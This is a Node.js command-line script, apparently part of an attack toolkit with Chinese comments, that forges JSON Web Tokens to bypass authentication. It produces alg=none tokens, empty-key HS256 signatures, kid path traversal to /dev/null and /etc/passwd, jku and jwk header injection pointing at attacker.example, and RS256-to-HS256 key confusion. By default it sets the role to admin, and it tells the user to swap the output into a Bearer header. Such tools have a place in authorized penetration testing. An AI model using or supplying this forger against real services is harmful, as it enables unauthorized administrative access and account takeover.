#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// jwt_advanced.mjs — JWT 进阶攻击变体：alg=none / 弱密钥（空 key）/ kid 路径遍历 / jku 与 jwk 注入 / RS256→HS256 混淆
// 用法: node tools/attacks/jwt_advanced.mjs <token> [--pubkey key.pem] [--payload '{"sub":"admin"}'] [--json]
import { createHmac } from "node:crypto";
import { readFileSync } from "node:fs";

const args = process.argv.slice(2);
const token = args.find((a) => !a.startsWith("--") && a.split(".").length === 3 && !a.includes("{"));
const jsonMode = args.includes("--json");
let pubkey = "";
const kpi = args.indexOf("--pubkey"); if (kpi >= 0) pubkey = args[kpi + 1] || "";
let customPayload = null;
const ppi = args.indexOf("--payload");
if (ppi >= 0) {
  try { customPayload = JSON.parse(args[ppi + 1]); } catch { customPayload = null; }
}
if (!token) { console.error("用法: node tools/attacks/jwt_advanced.mjs <token> [--pubkey key.pem] [--payload json] [--json]"); process.exit(2); }
const [h64, p64] = token.split(".");
let header = {}, payload = {};
try { header = JSON.parse(Buffer.from(h64, "base64url").toString()); } catch { header = {}; }
try { payload = JSON.parse(Buffer.from(p64, "base64url").toString()); } catch { payload = {}; }
const enc = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");
const basePayload = customPayload ? Object.assign({}, payload, customPayload) : Object.assign({}, payload, { role: "admin" });
const variants = {};

// 1) alg none
variants.alg_none = enc({ alg: "none", typ: "JWT" }) + "." + enc(basePayload) + ".";

// 2) 空密钥 HS256
function hsSign(h, p, key) {
  const data = enc(h) + "." + enc(p);
  const sig = createHmac("sha256", Buffer.from(key, "utf8")).update(data).digest("base64url");
  return data + "." + sig;
}
variants.empty_key_hs256 = hsSign({ alg: "HS256", typ: "JWT" }, basePayload, "");

// 3) kid 路径遍历（空文件/known file 密钥）
variants.kid_traversal = hsSign({ alg: "HS256", typ: "JWT", kid: "../../../../dev/null" }, basePayload, "");
let passwdContent = "root:x:0:0:root:/root:/bin/sh\n";
try { passwdContent = readFileSync("/etc/passwd", "utf8").slice(0, 64); } catch { /* Windows or unreadable: fall back to known prefix */ }
variants.kid_etc_passwd = hsSign({ alg: "HS256", typ: "JWT", kid: "/etc/passwd" }, basePayload, passwdContent);

// 4) jku / jwk 头注入（指向攻击者 JWKS）
const jwk = { kty: "oct", k: Buffer.from("attacker-secret").toString("base64url"), alg: "HS256", use: "sig" };
variants.jku_header = hsSign({ alg: "HS256", typ: "JWT", jku: "https://attacker.example/jwks.json" }, basePayload, "attacker-secret");
variants.jwk_header = hsSign({ alg: "HS256", typ: "JWT", jwk }, basePayload, "attacker-secret");

// 5) RS256→HS256 混淆（若给了公钥 PEM）
if (pubkey) {
  try {
    const pem = readFileSync(pubkey, "utf8");
    variants.rs256_hs256_confusion = hsSign({ alg: "HS256", typ: "JWT" }, basePayload, pem);
  } catch (e) {
    variants.rs256_hs256_confusion = "ERROR: cannot read pubkey: " + String(e.message || e);
  }
}
const out = { tokenInfo: { header, payload }, note: "将各 variant 替换 Authorization: Bearer <token> 测试；alg_none 需目标未校验 alg", variants };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log("JWT-ADVANCED variants=" + Object.keys(variants).length);
  for (const [k, v] of Object.entries(variants)) console.log("# " + k + "\n" + v + "\n");
}
